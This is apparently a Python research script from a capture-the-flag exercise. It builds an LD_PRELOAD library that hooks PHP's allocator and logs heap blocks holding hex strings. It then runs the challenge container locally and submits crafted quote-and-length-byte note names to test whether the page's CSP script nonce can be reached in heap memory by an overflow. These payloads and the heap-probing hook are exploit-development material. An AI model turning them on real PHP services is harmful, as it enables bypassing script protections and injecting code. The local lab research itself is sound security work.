#!/usr/bin/env python3
from __future__ import annotations

import collections
import importlib.util
import json
import os
import re
import subprocess
import time
import urllib.parse
from pathlib import Path


ROOT = Path(__file__).resolve().parent
CHAL_ROOT = ROOT.parents[2]
WORK = ROOT / "work"
BASE = "http://127.0.0.1:28080"
CONTAINER = "xdd-codex08-rawnonce"
PRELOAD_C = WORK / "86_live_raw_nonce_locator.c"
PRELOAD_SO = WORK / "86_live_raw_nonce_locator.so"
REMOTE_LOG = "/tmp/codex86_rawnonce.log"
JSON_OUT = ROOT / "86_live_raw_nonce_locator.json"
TEXT_OUT = ROOT / "86_live_raw_nonce_locator.out"


def load_probe72():
    spec = importlib.util.spec_from_file_location("probe72", ROOT / "72_ldpreload_folio_alloc_logger.py")
    if spec is None or spec.loader is None:
        raise RuntimeError("cannot load probe72")
    module = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(module)
    return module


probe72 = load_probe72()


C_SOURCE = r'''
#define _GNU_SOURCE
#include <dlfcn.h>
#include <fcntl.h>
#include <stddef.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/syscall.h>
#include <unistd.h>

struct ent { void *ptr; size_t size; };
static struct ent ents[32768];
static __thread int guard;
static int log_fd = -2;
static unsigned long seq_no;
static void *folio_name_ptr;
static int folio_alloc_count;

static int get_log_fd(void) {
    if (log_fd != -2) return log_fd;
    const char *path = getenv("CODEX86_LOG");
    if (!path || !*path) path = "/tmp/codex86_rawnonce.log";
    log_fd = syscall(SYS_open, path, O_WRONLY | O_CREAT | O_APPEND, 0666);
    return log_fd;
}

static void write_line(const char *line) {
    int fd = get_log_fd();
    if (fd >= 0 && line) syscall(SYS_write, fd, line, strlen(line));
}

static const char *base_name(const char *s) {
    if (!s) return "?";
    const char *p = strrchr(s, '/');
    return p ? p + 1 : s;
}

static int is_folio_caller(void *caller) {
    Dl_info info;
    memset(&info, 0, sizeof(info));
    if (caller) dladdr(caller, &info);
    return info.dli_fname && strstr(base_name(info.dli_fname), "folio.so");
}

static void map_del(void *ptr) {
    if (!ptr) return;
    for (size_t i = 0; i < sizeof(ents)/sizeof(ents[0]); i++) {
        if (ents[i].ptr == ptr) {
            ents[i].ptr = NULL;
            ents[i].size = 0;
            return;
        }
    }
}

static void map_set(void *ptr, size_t size) {
    if (!ptr) return;
    map_del(ptr);
    for (size_t i = 0; i < sizeof(ents)/sizeof(ents[0]); i++) {
        if (!ents[i].ptr) {
            ents[i].ptr = ptr;
            ents[i].size = size;
            return;
        }
    }
}

static int is_hex(unsigned char c) {
    return (c >= '0' && c <= '9') || (c >= 'a' && c <= 'f');
}

static void hex_dump(char *out, size_t outsz, const unsigned char *p, size_t n) {
    static const char hx[] = "0123456789abcdef";
    if (!outsz) return;
    if (!p || outsz < 3) {
        out[0] = 0;
        return;
    }
    size_t maxn = (outsz - 1) / 2;
    if (n > maxn) n = maxn;
    for (size_t i = 0; i < n; i++) {
        out[i * 2] = hx[p[i] >> 4];
        out[i * 2 + 1] = hx[p[i] & 15];
    }
    out[n * 2] = 0;
}

static void dump_live_hex32(const char *phase) {
    if (!folio_name_ptr) return;
    for (size_t i = 0; i < sizeof(ents)/sizeof(ents[0]); i++) {
        if (!ents[i].ptr || ents[i].size < 32 || ents[i].size > 4096) continue;
        unsigned char *p = (unsigned char *)ents[i].ptr;
        size_t max = ents[i].size > 256 ? 256 : ents[i].size;
        for (size_t off = 0; off + 32 <= max; off++) {
            int ok = 1;
            for (size_t j = 0; j < 32; j++) {
                if (!is_hex(p[off + j])) {
                    ok = 0;
                    break;
                }
            }
            if (!ok) continue;
            if (off > 0 && is_hex(p[off - 1])) continue;
            if (off + 32 < max && is_hex(p[off + 32])) continue;
            char dump[129];
            size_t start = off >= 24 ? off - 24 : 0;
            size_t n = ents[i].size - start;
            if (n > 64) n = 64;
            hex_dump(dump, sizeof(dump), p + start, n);
            long block_delta = (long)((char *)ents[i].ptr - (char *)folio_name_ptr);
            long value_delta = (long)((char *)ents[i].ptr + off - (char *)folio_name_ptr);
            char text[40];
            memcpy(text, p + off, 32);
            text[32] = 0;
            char line[512];
            unsigned long seq = __sync_add_and_fetch(&seq_no, 1);
            snprintf(
                line,
                sizeof(line),
                "seq=%lu pid=%ld kind=hex32 phase=%s ptr=%p size=%zu off=%zu folio=%p block_delta=%ld value_delta=%ld text=%s around=%s\n",
                seq,
                (long)getpid(),
                phase,
                ents[i].ptr,
                ents[i].size,
                off,
                folio_name_ptr,
                block_delta,
                value_delta,
                text,
                dump
            );
            write_line(line);
        }
    }
}

void *_emalloc(size_t size) {
    static void *(*real_fn)(size_t);
    if (!real_fn) real_fn = dlsym(RTLD_NEXT, "_emalloc");
    void *ret = real_fn ? real_fn(size) : NULL;
    if (!guard) {
        guard = 1;
        map_set(ret, size);
        if (is_folio_caller(__builtin_return_address(0))) {
            if (folio_alloc_count >= 3) {
                folio_alloc_count = 0;
                folio_name_ptr = NULL;
            }
            if (folio_alloc_count == 0) {
                folio_name_ptr = ret;
                char line[256];
                unsigned long seq = __sync_add_and_fetch(&seq_no, 1);
                snprintf(line, sizeof(line), "seq=%lu pid=%ld kind=folio_first size=%zu ret=%p\n", seq, (long)getpid(), size, ret);
                write_line(line);
                dump_live_hex32("first_folio");
            }
            folio_alloc_count++;
        }
        guard = 0;
    }
    return ret;
}

void *_erealloc(void *ptr, size_t size) {
    static void *(*real_fn)(void *, size_t);
    if (!real_fn) real_fn = dlsym(RTLD_NEXT, "_erealloc");
    void *ret = real_fn ? real_fn(ptr, size) : NULL;
    if (!guard) {
        guard = 1;
        map_del(ptr);
        map_set(ret, size);
        guard = 0;
    }
    return ret;
}

void _efree(void *ptr) {
    static void (*real_fn)(void *);
    if (!real_fn) real_fn = dlsym(RTLD_NEXT, "_efree");
    if (!guard) {
        guard = 1;
        map_del(ptr);
        guard = 0;
    }
    if (real_fn) real_fn(ptr);
}
'''


def run(cmd: list[str], timeout: int = 60) -> subprocess.CompletedProcess[str]:
    return subprocess.run(cmd, cwd=str(CHAL_ROOT), stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True, timeout=timeout)


def compile_preload() -> dict:
    WORK.mkdir(exist_ok=True)
    PRELOAD_C.write_text(C_SOURCE)
    p = run(
        [
            "/Users/jeromequeck/CTF/sandbox/box",
            str(ROOT),
            "bash",
            "-lc",
            "gcc -shared -fPIC -O2 -Wall -Wextra -o work/86_live_raw_nonce_locator.so work/86_live_raw_nonce_locator.c -ldl",
        ],
        timeout=60,
    )
    if p.returncode != 0 or not PRELOAD_SO.exists():
        raise RuntimeError(f"compile failed\nstdout={p.stdout}\nstderr={p.stderr}")
    return {"stdout": p.stdout, "stderr": p.stderr, "so_size": PRELOAD_SO.stat().st_size}


def req(path: str, data: bytes | None = None, headers: dict[str, str] | None = None, timeout: int = 8) -> tuple[int, dict, bytes]:
    import urllib.error
    import urllib.request

    class NoRedirect(urllib.request.HTTPRedirectHandler):
        def redirect_request(self, req, fp, code, msg, headers, newurl):
            return None

    opener = urllib.request.build_opener(NoRedirect)
    request = urllib.request.Request(BASE + path, data=data, headers=headers or {})
    try:
        with opener.open(request, timeout=timeout) as res:
            return res.status, dict(res.headers), res.read(800000)
    except urllib.error.HTTPError as exc:
        return exc.code, dict(exc.headers), exc.read(800000)
    except Exception as exc:
        return 0, {"X-Codex-Error": type(exc).__name__ + ":" + str(exc)}, b""


def start_stack() -> None:
    for name in [CONTAINER, "xdd-codex08-local"]:
        subprocess.run(["docker", "rm", "-f", name], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    p = run(
        [
            "docker", "run", "-d",
            "--name", CONTAINER,
            "--platform", "linux/amd64",
            "-v", f"{PRELOAD_SO}:/tmp/codex86_preload.so:ro",
            "-e", "LD_PRELOAD=/tmp/codex86_preload.so",
            "-e", f"CODEX86_LOG={REMOTE_LOG}",
            "-e", "PRIVATE_RECEIPT=NHNC{codex08_local_receipt_dom_clobber}",
            "-e", "STAMP_DIFFICULTY=1",
            "-p", "28080:8080",
            "-p", "28081:8081",
            probe72.IMAGE,
        ],
        timeout=40,
    )
    if p.returncode != 0:
        raise RuntimeError(f"docker run failed\nstdout={p.stdout}\nstderr={p.stderr}")
    for _ in range(80):
        status, _headers, _body = req("/")
        if status == 200:
            return
        time.sleep(0.2)
    raise RuntimeError("stack not ready")


def stop_stack() -> None:
    subprocess.run(["docker", "rm", "-f", CONTAINER], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)


def docker_exec(script: str, timeout: int = 20) -> subprocess.CompletedProcess[str]:
    return run(["docker", "exec", CONTAINER, "bash", "-lc", script], timeout=timeout)


def log_size() -> int:
    p = docker_exec(f"stat -c%s {REMOTE_LOG} 2>/dev/null || echo 0", timeout=10)
    try:
        return int((p.stdout.strip().splitlines() or ["0"])[-1])
    except ValueError:
        return 0


def log_from(offset: int) -> str:
    p = docker_exec(
        f"sz=$(stat -c%s {REMOTE_LOG} 2>/dev/null || echo 0); "
        f"if [ \"$sz\" -ge {offset} ]; then tail -c +{offset + 1} {REMOTE_LOG}; else cat {REMOTE_LOG}; fi",
        timeout=20,
    )
    return p.stdout


def create_note(name: bytes, slot: str) -> str:
    body = b"&".join(
        [
            b"name=" + urllib.parse.quote_from_bytes(name).encode(),
            b"memo=",
            b"slot=" + urllib.parse.quote(slot).encode(),
        ]
    )
    status, headers, body_bytes = req("/draft.php", body, {"Content-Type": "application/x-www-form-urlencoded"})
    loc = headers.get("Location", "")
    if status != 303 or "id=" not in loc:
        raise RuntimeError(f"draft failed status={status} loc={loc!r} body={body_bytes[:200]!r}")
    return loc


HEX_RE = re.compile(
    r"kind=hex32 phase=(?P<phase>\S+) ptr=(?P<ptr>\S+) size=(?P<size>\d+) off=(?P<off>\d+) "
    r"folio=(?P<folio>\S+) block_delta=(?P<block_delta>-?\d+) value_delta=(?P<value_delta>-?\d+) text=(?P<text>[0-9a-f]{32})"
)
FOLIO_RE = re.compile(r"kind=folio_first size=(?P<size>\d+) ret=(?P<ret>\S+)")


def parse(raw: str) -> dict:
    folios = []
    hits = []
    for line in raw.splitlines():
        m = FOLIO_RE.search(line)
        if m:
            folios.append({"size": int(m.group("size")), "ret": m.group("ret")})
        m = HEX_RE.search(line)
        if m:
            d = m.groupdict()
            d["size"] = int(d["size"])
            d["off"] = int(d["off"])
            d["block_delta"] = int(d["block_delta"])
            d["value_delta"] = int(d["value_delta"])
            hits.append(d)
    return {"raw_line_count": len(raw.splitlines()), "folios": folios, "hits": hits}


def escaped_len(data: bytes) -> int:
    total = 0
    for b in data:
        if b == ord("&"):
            total += 5
        elif b in (ord("<"), ord(">")):
            total += 4
        elif b in (ord('"'), ord("'")):
            total += 6
        else:
            total += 1
    return total


def cases() -> list[tuple[str, bytes]]:
    return [
        ("normal", b"normal-codex86"),
        ("known_raw", b"''''" + (0x1800).to_bytes(2, "little")),
        ("q32", b"'" * 32),
        ("q52", b"'" * 52),
        ("q224_empty", b"'" * 224),
        ("q512", b"'" * 512),
        ("q518_len1800", b"'" * 518 + (0x1800).to_bytes(2, "little")),
    ]


def main() -> int:
    probe72.ensure_dist_and_image()
    compile_info = compile_preload()
    start_stack()
    results = []
    try:
        for idx, (label, name) in enumerate(cases()):
            loc = create_note(name, f"codex86-{idx}")
            offset = log_size()
            status, headers, body = req(loc + "&" + urllib.parse.urlencode({"carry": "C86"}), timeout=6)
            time.sleep(0.1)
            raw = log_from(offset)
            log_path = WORK / f"86_rawnonce_{label}.log"
            log_path.write_text(raw)
            parsed = parse(raw)
            write_end = escaped_len(name) + 25
            reachable_hits = [h for h in parsed["hits"] if 0 <= h["value_delta"] <= write_end or 0 <= h["block_delta"] <= write_end]
            csp = headers.get("Content-Security-Policy", "")
            csp_m = re.search(r"script-src 'nonce-([0-9a-f]{32})'", csp)
            csp_nonce = csp_m.group(1) if csp_m else None
            matching_hits = [h for h in parsed["hits"] if h["text"] == csp_nonce]
            results.append(
                {
                    "label": label,
                    "name_len": len(name),
                    "escaped_len": escaped_len(name),
                    "write_end": write_end,
                    "status": status,
                    "error": headers.get("X-Codex-Error"),
                    "normal_nonce": bool(re.search(r"script-src 'nonce-[0-9a-f]{32}'", csp)),
                    "csp_nonce": csp_nonce,
                    "body_len": len(body),
                    "log_path": str(log_path.relative_to(ROOT)),
                    "parsed": parsed,
                    "matching_hits": matching_hits,
                    "reachable_hits": reachable_hits,
                }
            )
    finally:
        stop_stack()

    reachable = [r for r in results if r["reachable_hits"]]
    out = {
        "compile": compile_info,
        "case_count": len(results),
        "status_counts": dict(collections.Counter(str(r["status"]) for r in results)),
        "reachable_case_count": len(reachable),
        "reachable": reachable,
        "results": results,
    }
    JSON_OUT.write_text(json.dumps(out, indent=2, sort_keys=True))
    lines = [
        "# live raw nonce locator",
        f"case_count={out['case_count']} status_counts={out['status_counts']} reachable_case_count={len(reachable)}",
    ]
    for r in results:
        hit_summ = [(h["block_delta"], h["value_delta"], h["size"], h["off"], h["text"]) for h in r["parsed"]["hits"][:8]]
        lines.append(
            f"{r['label']}: status={r['status']} err={r['error']} normal_nonce={r['normal_nonce']} "
            f"csp_nonce={r['csp_nonce']} write_end={r['write_end']} folio={r['parsed']['folios']} hits={hit_summ} "
            f"matching={[(h['block_delta'], h['value_delta'], h['text']) for h in r['matching_hits']]} "
            f"reachable={[(h['block_delta'], h['value_delta'], h['text']) for h in r['reachable_hits']]} log={r['log_path']}"
        )
    TEXT_OUT.write_text("\n".join(lines) + "\n")
    print(TEXT_OUT.read_text())
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
